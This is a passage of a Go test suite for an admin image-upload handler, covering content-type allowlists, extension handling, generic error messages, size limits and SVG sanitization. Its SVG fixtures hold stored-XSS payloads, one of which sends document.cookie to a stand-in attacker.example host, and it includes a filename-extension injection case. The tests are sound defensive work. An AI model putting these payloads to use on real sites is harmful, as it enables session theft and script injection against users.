		req := httptest.NewRequest(http.MethodPost, "/admin/uploads", mp)
		req.Header.Set("Content-Type", ct)
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		if rec.Code != http.StatusOK {
			t.Fatalf("upload %d: status %d body=%s", i, rec.Code, rec.Body.String())
		}
	}

	calls := storage.calls()
	if len(calls) != 2 {
		t.Fatalf("expected 2 storage calls; got %d", len(calls))
	}
	wantKey := "uploads/sha256/" + expectedHash + ".png"
	for i, c := range calls {
		if c.key != wantKey {
			t.Errorf("call %d key: want %q, got %q", i, wantKey, c.key)
		}
	}
	if calls[0].key != calls[1].key {
		t.Errorf("identical bodies must produce identical keys; got %q vs %q", calls[0].key, calls[1].key)
	}
}

// TestHandler_ExtensionFromContentType pins: when the uploaded
// filename has no extension (paste from clipboard, drag from a
// "untitled" capture), the handler infers the extension from the
// Content-Type header. SVG requires explicit opt-in via
// Opts.AllowedContentTypes because it is excluded from the default
// allowlist (SVG can carry executable script elements).
func TestHandler_ExtensionFromContentType(t *testing.T) {
	cases := []struct {
		name    string
		ct      string
		wantExt string
		opts    uploads.Opts
	}{
		{"png", "image/png", ".png", uploads.Opts{}},
		{"jpeg", "image/jpeg", ".jpg", uploads.Opts{}},
		{"gif", "image/gif", ".gif", uploads.Opts{}},
		{"webp", "image/webp", ".webp", uploads.Opts{}},
		// SVG is not in the default allowlist; opt in explicitly.
		{"svg", "image/svg+xml", ".svg", uploads.Opts{AllowedContentTypes: []string{"image/svg+xml"}}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			storage := &stubStorage{}
			h := uploads.NewHandler(storage, c.opts)
			ct, body := buildMultipart(t, "image", "noext", c.ct, []byte("BYTES"))
			req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
			req.Header.Set("Content-Type", ct)
			rec := httptest.NewRecorder()
			h.ServeHTTP(rec, req)
			if rec.Code != http.StatusOK {
				t.Fatalf("status %d body=%s", rec.Code, rec.Body.String())
			}
			calls := storage.calls()
			if !strings.HasSuffix(calls[0].key, c.wantExt) {
				t.Errorf("want key ending in %q; got %q", c.wantExt, calls[0].key)
			}
		})
	}
}

// TestHandler_RejectsMissingImageField pins: requests missing the
// `image` form field return 400 + EasyMDE error envelope.
func TestHandler_RejectsMissingImageField(t *testing.T) {
	h := uploads.NewHandler(&stubStorage{}, uploads.Opts{})
	ct, body := buildMultipart(t, "wrongname", "x.png", "image/png", []byte("BYTES"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)

	if rec.Code != http.StatusBadRequest {
		t.Errorf("missing 'image' field: want 400; got %d", rec.Code)
	}
	if got := rec.Header().Get("X-Content-Type-Options"); got != "nosniff" {
		t.Errorf("error: X-Content-Type-Options = %q, want nosniff", got)
	}
	var resp map[string]string
	_ = json.Unmarshal(rec.Body.Bytes(), &resp)
	if resp["error"] == "" {
		t.Errorf("error response missing 'error' key; body=%s", rec.Body.String())
	}
}

// TestHandler_RejectsNonImageContentType pins the Content-Type
// allowlist: text/plain, application/pdf, etc. produce 400.
func TestHandler_RejectsNonImageContentType(t *testing.T) {
	h := uploads.NewHandler(&stubStorage{}, uploads.Opts{})
	ct, body := buildMultipart(t, "image", "x.txt", "text/plain", []byte("HELLO"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)

	if rec.Code != http.StatusBadRequest {
		t.Errorf("non-image content-type: want 400; got %d body=%s", rec.Code, rec.Body.String())
	}
}

// TestHandler_AcceptsContentTypeWithCharsetParam pins: some browsers
// send `image/png; charset=binary`. The handler must strip parameters
// before matching against the allowlist.
func TestHandler_AcceptsContentTypeWithCharsetParam(t *testing.T) {
	h := uploads.NewHandler(&stubStorage{}, uploads.Opts{})
	ct, body := buildMultipart(t, "image", "x.png", "image/png; charset=binary", []byte("\x89PNG\r\n"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Errorf("content-type with charset param should be accepted; got %d body=%s", rec.Code, rec.Body.String())
	}
}

// TestHandler_OptsCustomAllowedContentTypes pins: passing a custom
// AllowedContentTypes overrides the default image-only allowlist.
func TestHandler_OptsCustomAllowedContentTypes(t *testing.T) {
	h := uploads.NewHandler(&stubStorage{}, uploads.Opts{AllowedContentTypes: []string{"application/pdf"}})
	ct, body := buildMultipart(t, "image", "x.pdf", "application/pdf", []byte("PDFBYTES"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Errorf("custom AllowedContentTypes should accept application/pdf; got %d body=%s", rec.Code, rec.Body.String())
	}

	// PNG should now be rejected — the override replaces the default.
	ct, body = buildMultipart(t, "image", "x.png", "image/png", []byte("PNG"))
	req = httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec = httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusBadRequest {
		t.Errorf("custom AllowedContentTypes should replace defaults (PNG no longer allowed); got %d", rec.Code)
	}
}

// TestHandler_AllowedContentTypes_FullAdditiveListEnablesSVGAlongsideDefaults
// is the regression test: the Opts.AllowedContentTypes
// godoc's PRIMARY recipe for "enable SVG on an existing image uploader"
// must be the FULL list (defaults + svg), because the field REPLACES
// rather than adds to the default allowlist. This test pins that the
// documented full-list recipe actually preserves PNG/JPEG/GIF/WebP
// alongside the newly-opted-in SVG — the exact property the stale
// "add it explicitly here" doc wording (pre-fix) would have silently
// violated for anyone who copied only []string{"image/svg+xml"}.
func TestHandler_AllowedContentTypes_FullAdditiveListEnablesSVGAlongsideDefaults(t *testing.T) {
	h := uploads.NewHandler(&stubStorage{}, uploads.Opts{
		AllowedContentTypes: []string{
			"image/png", "image/jpeg", "image/gif", "image/webp",
			"image/svg+xml",
		},
	})

	// PNG must still be accepted — the full-list recipe is additive in
	// effect even though the field itself replaces.
	ct, body := buildMultipart(t, "image", "x.png", "image/png", []byte("\x89PNG\r\n"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Errorf("PNG must still be accepted when the full default list is included alongside svg; got %d body=%s", rec.Code, rec.Body.String())
	}

	// SVG must also be accepted (the newly opted-in type).
	ct, body = buildMultipart(t, "image", "x.svg", "image/svg+xml", []byte("<svg/>"))
	req = httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec = httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Errorf("SVG must be accepted when opted in via the full additive list; got %d body=%s", rec.Code, rec.Body.String())
	}
}

// TestHandler_OptsCustomPrefix pins: Opts.Prefix overrides the
// default "uploads/" so projects with multiple buckets / multiple
// upload endpoints can keep their key namespaces disjoint.
func TestHandler_OptsCustomPrefix(t *testing.T) {
	storage := &stubStorage{}
	h := uploads.NewHandler(storage, uploads.Opts{Prefix: "blog-images/"})
	ct, body := buildMultipart(t, "image", "x.png", "image/png", []byte("BYTES"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("status %d body=%s", rec.Code, rec.Body.String())
	}
	calls := storage.calls()
	if !strings.HasPrefix(calls[0].key, "blog-images/sha256/") {
		t.Errorf("key should respect custom Prefix; got %q", calls[0].key)
	}
}

// TestHandler_StorageError pins: a storage backend failure produces 500
// with a generic "upload failed" body — backend detail (bucket name,
// endpoint host, RequestID) is NOT leaked to the client.
func TestHandler_StorageError(t *testing.T) {
	storage := &stubStorage{returnError: errors.New("s3.us-east-1.amazonaws.com: connection refused")}
	h := uploads.NewHandler(storage, uploads.Opts{})
	ct, body := buildMultipart(t, "image", "x.png", "image/png", []byte("BYTES"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)

	if rec.Code != http.StatusInternalServerError {
		t.Errorf("storage error should produce 500; got %d body=%s", rec.Code, rec.Body.String())
	}
	// The response body must be the generic message — no endpoint/bucket detail.
	var resp map[string]string
	if err := json.Unmarshal(rec.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode error response: %v body=%s", err, rec.Body.String())
	}
	if resp["error"] != "upload failed" {
		t.Errorf("response body must be generic 'upload failed'; got %q", resp["error"])
	}
	if strings.Contains(rec.Body.String(), "amazonaws.com") || strings.Contains(rec.Body.String(), "connection refused") {
		t.Errorf("response must not leak backend detail; got %s", rec.Body.String())
	}
}

// TestHandler_OversizedUpload pins: bodies larger than MaxBytes are
// rejected at the http.MaxBytesReader / ParseMultipartForm boundary with 413.
func TestHandler_OversizedUpload(t *testing.T) {
	h := uploads.NewHandler(&stubStorage{}, uploads.Opts{MaxBytes: 16})
	bigBytes := bytes.Repeat([]byte("X"), 1024)
	ct, body := buildMultipart(t, "image", "x.png", "image/png", bigBytes)
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)

	if rec.Code != http.StatusRequestEntityTooLarge {
		t.Errorf("oversized upload should produce 413 (#5460); got %d body=%s", rec.Code, rec.Body.String())
	}
	if !strings.Contains(rec.Body.String(), "file too large (max 16 bytes)") {
		t.Errorf("sub-MiB cap must be stated in bytes; got %s", rec.Body.String())
	}
}

// TestHandler_NilHandlerServeHTTP pins: a nil Handler responds with
// 500 instead of panicking — defensive against a misconfiguration
// where NewHandler returned nil and the caller still mounted it.
func TestHandler_NilHandlerServeHTTP(t *testing.T) {
	var h *uploads.Handler
	rec := httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", nil)
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusInternalServerError {
		t.Errorf("nil handler ServeHTTP: want 500; got %d", rec.Code)
	}
}

// TestRegisterRoutes_NilHandlerOrMuxIsNoop pins: defensive nil
// guards on RegisterRoutes don't panic.
func TestRegisterRoutes_NilHandlerOrMuxIsNoop(t *testing.T) {
	var h *uploads.Handler
	mux := http.NewServeMux()
	h.RegisterRoutes(mux, "/admin")

	h2 := uploads.NewHandler(&stubStorage{}, uploads.Opts{})
	h2.RegisterRoutes(nil, "/admin")
}

// TestHandler_FilenameExtInjection_SecurityFix pins the P1 security
// fix: a multipart part with Content-Type:image/png but
// filename=evil.html must be stored with a .png extension (derived
// from Content-Type), NOT .html (from filename). Before the fix the
// handler took the extension from hdr.Filename, which is
// attacker-controlled — a CDN/browser serving the object by its
// .html key would execute it as HTML/script.
//
// RED-before behavior: key ends ".html" (extension from filename).
// GREEN-after behavior: key ends ".png" (extension from Content-Type).
func TestHandler_FilenameExtInjection_SecurityFix(t *testing.T) {
	storage := &stubStorage{}
	h := uploads.NewHandler(storage, uploads.Opts{})

	// Content-Type says image/png but filename says evil.html.
	ct, body := buildMultipart(t, "image", "evil.html", "image/png", []byte("\x89PNG\r\n"))
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("status %d body=%s", rec.Code, rec.Body.String())
	}
	calls := storage.calls()
	if len(calls) == 0 {
		t.Fatal("expected one storage call")
	}
	key := calls[0].key
	if strings.HasSuffix(key, ".html") {
		t.Errorf("filename extension injection: key must NOT end .html; got %q", key)
	}
	if !strings.HasSuffix(key, ".png") {
		t.Errorf("key must end .png (derived from Content-Type); got %q", key)
	}
}

// TestHandler_SVGRejectedByDefault_SecurityFix pins the P2 security
// fix: image/svg+xml is excluded from the default allowlist. SVG
// files can carry <script> and <foreignObject> elements; without a
// downstream sanitizer they are a stored-XSS vector. Projects must
// explicitly opt in via Opts.AllowedContentTypes.
//
// RED-before behavior: SVG accepted by default (in defaultAllowedContentTypes).
// GREEN-after behavior: SVG rejected with 400 unless opted in.
func TestHandler_SVGRejectedByDefault_SecurityFix(t *testing.T) {
	t.Run("rejected_by_default", func(t *testing.T) {
		h := uploads.NewHandler(&stubStorage{}, uploads.Opts{})
		ct, body := buildMultipart(t, "image", "x.svg", "image/svg+xml", []byte("<svg><script>alert(1)</script></svg>"))
		req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
		req.Header.Set("Content-Type", ct)
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		if rec.Code != http.StatusBadRequest {
			t.Errorf("SVG must be rejected by default; got %d body=%s", rec.Code, rec.Body.String())
		}
	})

	t.Run("accepted_when_opted_in", func(t *testing.T) {
		h := uploads.NewHandler(&stubStorage{}, uploads.Opts{
			AllowedContentTypes: []string{"image/svg+xml"},
		})
		ct, body := buildMultipart(t, "image", "x.svg", "image/svg+xml", []byte("<svg/>"))
		req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
		req.Header.Set("Content-Type", ct)
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		if rec.Code != http.StatusOK {
			t.Errorf("SVG opted in via AllowedContentTypes must be accepted; got %d body=%s", rec.Code, rec.Body.String())
		}
	})

	t.Run("svg_with_charset_param_rejected_by_default", func(t *testing.T) {
		// Some browsers send image/svg+xml; charset=utf-8. Even with the
		// parameter suffix, SVG must still be rejected by default.
		h := uploads.NewHandler(&stubStorage{}, uploads.Opts{})
		ct, body := buildMultipart(t, "image", "x.svg", "image/svg+xml; charset=utf-8", []byte("<svg/>"))
		req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
		req.Header.Set("Content-Type", ct)
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		if rec.Code != http.StatusBadRequest {
			t.Errorf("SVG with charset param must be rejected by default; got %d body=%s", rec.Code, rec.Body.String())
		}
	})
}

// =============================================================================
// SVG sanitization on the opted-in image/svg+xml path.
// When image/svg+xml is opted in, the handler must strip <script>,
// <foreignObject>, on* event handlers, and javascript: hrefs before storing,
// to prevent stored XSS via CDN-served SVG.
// =============================================================================

// TestHandler_SVGSanitization_ScriptStripped asserts that a <script> element
// in an opted-in SVG upload is stripped from the stored bytes.
func TestHandler_SVGSanitization_ScriptStripped(t *testing.T) {
	st := &stubStorage{}
	h := uploads.NewHandler(st, uploads.Opts{
		AllowedContentTypes: []string{"image/svg+xml"},
	})
	svgWithScript := []byte(`<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.cookie)</script><circle r="10"/></svg>`)
	ct, body := buildMultipart(t, "image", "x.svg", "image/svg+xml", svgWithScript)
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("opted-in SVG with script: want 200; got %d body=%s", rec.Code, rec.Body.String())
	}
	calls := st.calls()
	if len(calls) != 1 {
		t.Fatalf("expected 1 storage call; got %d", len(calls))
	}
	stored := string(calls[0].body)
	if strings.Contains(stored, "<script") || strings.Contains(stored, "alert(") {
		t.Errorf("<script> or its payload survived sanitization; stored bytes: %s", stored)
	}
}

// TestHandler_SVGSanitization_ForeignObjectStripped asserts that a
// <foreignObject> element is stripped from opted-in SVG uploads.
func TestHandler_SVGSanitization_ForeignObjectStripped(t *testing.T) {
	st := &stubStorage{}
	h := uploads.NewHandler(st, uploads.Opts{
		AllowedContentTypes: []string{"image/svg+xml"},
	})
	svgWithFO := []byte(`<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><div onmouseover="steal()">click</div></foreignObject></svg>`)
	ct, body := buildMultipart(t, "image", "x.svg", "image/svg+xml", svgWithFO)
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("opted-in SVG with foreignObject: want 200; got %d body=%s", rec.Code, rec.Body.String())
	}
	calls := st.calls()
	if len(calls) != 1 {
		t.Fatalf("expected 1 storage call; got %d", len(calls))
	}
	stored := string(calls[0].body)
	if strings.Contains(strings.ToLower(stored), "foreignobject") {
		t.Errorf("<foreignObject> survived sanitization; stored bytes: %s", stored)
	}
}

// TestHandler_SVGSanitization_OnHandlerAttributeStripped asserts that
// on* event-handler attributes are stripped from opted-in SVG uploads.
func TestHandler_SVGSanitization_OnHandlerAttributeStripped(t *testing.T) {
	st := &stubStorage{}
	h := uploads.NewHandler(st, uploads.Opts{
		AllowedContentTypes: []string{"image/svg+xml"},
	})
	svgWithOnLoad := []byte(`<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('//attacker.example/'+document.cookie)"><circle r="5"/></svg>`)
	ct, body := buildMultipart(t, "image", "x.svg", "image/svg+xml", svgWithOnLoad)
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("opted-in SVG with onload: want 200; got %d body=%s", rec.Code, rec.Body.String())
	}
	calls := st.calls()
	if len(calls) != 1 {
		t.Fatalf("expected 1 storage call; got %d", len(calls))
	}
	stored := string(calls[0].body)
	if strings.Contains(stored, "onload=") || strings.Contains(stored, "attacker.example") {
		t.Errorf("on* event handler survived sanitization; stored bytes: %s", stored)
	}
}

// TestHandler_SVGSanitization_JavascriptHrefNeutralised asserts that
// javascript: hrefs in opted-in SVG uploads are replaced with "#".
func TestHandler_SVGSanitization_JavascriptHrefNeutralised(t *testing.T) {
	st := &stubStorage{}
	h := uploads.NewHandler(st, uploads.Opts{
		AllowedContentTypes: []string{"image/svg+xml"},
	})
	svgWithJSHref := []byte(`<svg xmlns="http://www.w3.org/2000/svg"><a href="javascript:alert(1)"><text>click</text></a></svg>`)
	ct, body := buildMultipart(t, "image", "x.svg", "image/svg+xml", svgWithJSHref)
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("opted-in SVG with javascript: href: want 200; got %d body=%s", rec.Code, rec.Body.String())
	}
	calls := st.calls()
	if len(calls) != 1 {
		t.Fatalf("expected 1 storage call; got %d", len(calls))
	}
	stored := string(calls[0].body)
	if strings.Contains(stored, "javascript:") {
		t.Errorf("javascript: href survived sanitization; stored bytes: %s", stored)
	}
}

// TestHandler_SVGSanitization_SafeSVGPreserved asserts that a clean SVG (no
// active content) is stored byte-for-functionally-similar output: the
// structure and visible elements must survive sanitization.
func TestHandler_SVGSanitization_SafeSVGPreserved(t *testing.T) {
	st := &stubStorage{}
	h := uploads.NewHandler(st, uploads.Opts{
		AllowedContentTypes: []string{"image/svg+xml"},
	})
	cleanSVG := []byte(`<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><circle cx="50" cy="50" r="40" fill="blue"/></svg>`)
	ct, body := buildMultipart(t, "image", "x.svg", "image/svg+xml", cleanSVG)
	req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("clean opted-in SVG: want 200; got %d body=%s", rec.Code, rec.Body.String())
	}
	calls := st.calls()
	if len(calls) != 1 {
		t.Fatalf("expected 1 storage call; got %d", len(calls))
	}
	stored := string(calls[0].body)
	// The circle element must survive.
	if !strings.Contains(stored, "circle") {
		t.Errorf("clean SVG circle element lost during sanitization; stored bytes: %s", stored)
	}
}

// TestHandler_MethodNotAllowed_SecurityFix pins the P3 fix: ServeHTTP
// rejects non-POST methods with 405 before any body parsing. This
// prevents GET/PUT/etc. from triggering multipart parsing and any
// downstream side-effects.
func TestHandler_MethodNotAllowed_SecurityFix(t *testing.T) {
	h := uploads.NewHandler(&stubStorage{}, uploads.Opts{})
	for _, method := range []string{http.MethodGet, http.MethodPut, http.MethodDelete, http.MethodPatch, http.MethodHead} {
		t.Run(method, func(t *testing.T) {
			req := httptest.NewRequest(method, "/admin/uploads", nil)
			rec := httptest.NewRecorder()
			h.ServeHTTP(rec, req)
			if rec.Code != http.StatusMethodNotAllowed {
				t.Errorf("%s /admin/uploads: want 405; got %d body=%s", method, rec.Code, rec.Body.String())
			}
		})
	}
}

// TestHandler_ParseErrorsAreGeneric pins the generic message: the multipart parse-error
// paths (ParseMultipartForm, FormFile) must emit a FIXED client-facing
// message, never the raw err.Error() — a parse error can carry transport /
// internal detail (reader addresses, MaxBytesError limits, the underlying
// multipart parse position) that should not reach the client. Distinct from
// the storage-FAILED 5xx path already covered by TestHandler_StorageError.
func TestHandler_ParseErrorsAreGeneric(t *testing.T) {
	t.Run("malformed_multipart_body", func(t *testing.T) {
		h := uploads.NewHandler(&stubStorage{}, uploads.Opts{})
		// A multipart Content-Type with a boundary that the body never
		// contains → ParseMultipartForm returns an error.
		req := httptest.NewRequest(http.MethodPost, "/admin/uploads",
			strings.NewReader("not actually a valid multipart body at all"))
		req.Header.Set("Content-Type", `multipart/form-data; boundary=does-not-appear-in-body`)
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)

		if rec.Code != http.StatusBadRequest {
			t.Fatalf("want 400; got %d body=%s", rec.Code, rec.Body.String())
		}
		var resp map[string]string
		if err := json.Unmarshal(rec.Body.Bytes(), &resp); err != nil {
			t.Fatalf("decode: %v body=%s", err, rec.Body.String())
		}
		if resp["error"] != "could not read upload" {
			t.Errorf("parse error must be the fixed message; got %q", resp["error"])
		}
		// Raw multipart-parser internals must not leak.
		for _, leak := range []string{"boundary", "EOF", "multipart", "does-not-appear"} {
			if strings.Contains(rec.Body.String(), leak) {
				t.Errorf("raw parse detail %q leaked into body: %s", leak, rec.Body.String())
			}
		}
	})

	t.Run("missing_image_field_is_generic", func(t *testing.T) {
		h := uploads.NewHandler(&stubStorage{}, uploads.Opts{})
		ct, body := buildMultipart(t, "wrongname", "x.png", "image/png", []byte("BYTES"))
		req := httptest.NewRequest(http.MethodPost, "/admin/uploads", body)
		req.Header.Set("Content-Type", ct)
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)

		if rec.Code != http.StatusBadRequest {
			t.Fatalf("want 400; got %d", rec.Code)
		}
		var resp map[string]string
		_ = json.Unmarshal(rec.Body.Bytes(), &resp)
		if resp["error"] != "missing 'image' file field" {
			t.Errorf("FormFile error must be the fixed message; got %q", resp["error"])
		}
		// http.ErrMissingFile's raw text ("no such file") must not leak.
		if strings.Contains(rec.Body.String(), "no such file") {
			t.Errorf("raw FormFile detail leaked: %s", rec.Body.String())
		}
	})
}

func sha256Sum(b []byte) []byte {
	sum := sha256.Sum256(b)
	return sum[:]
}
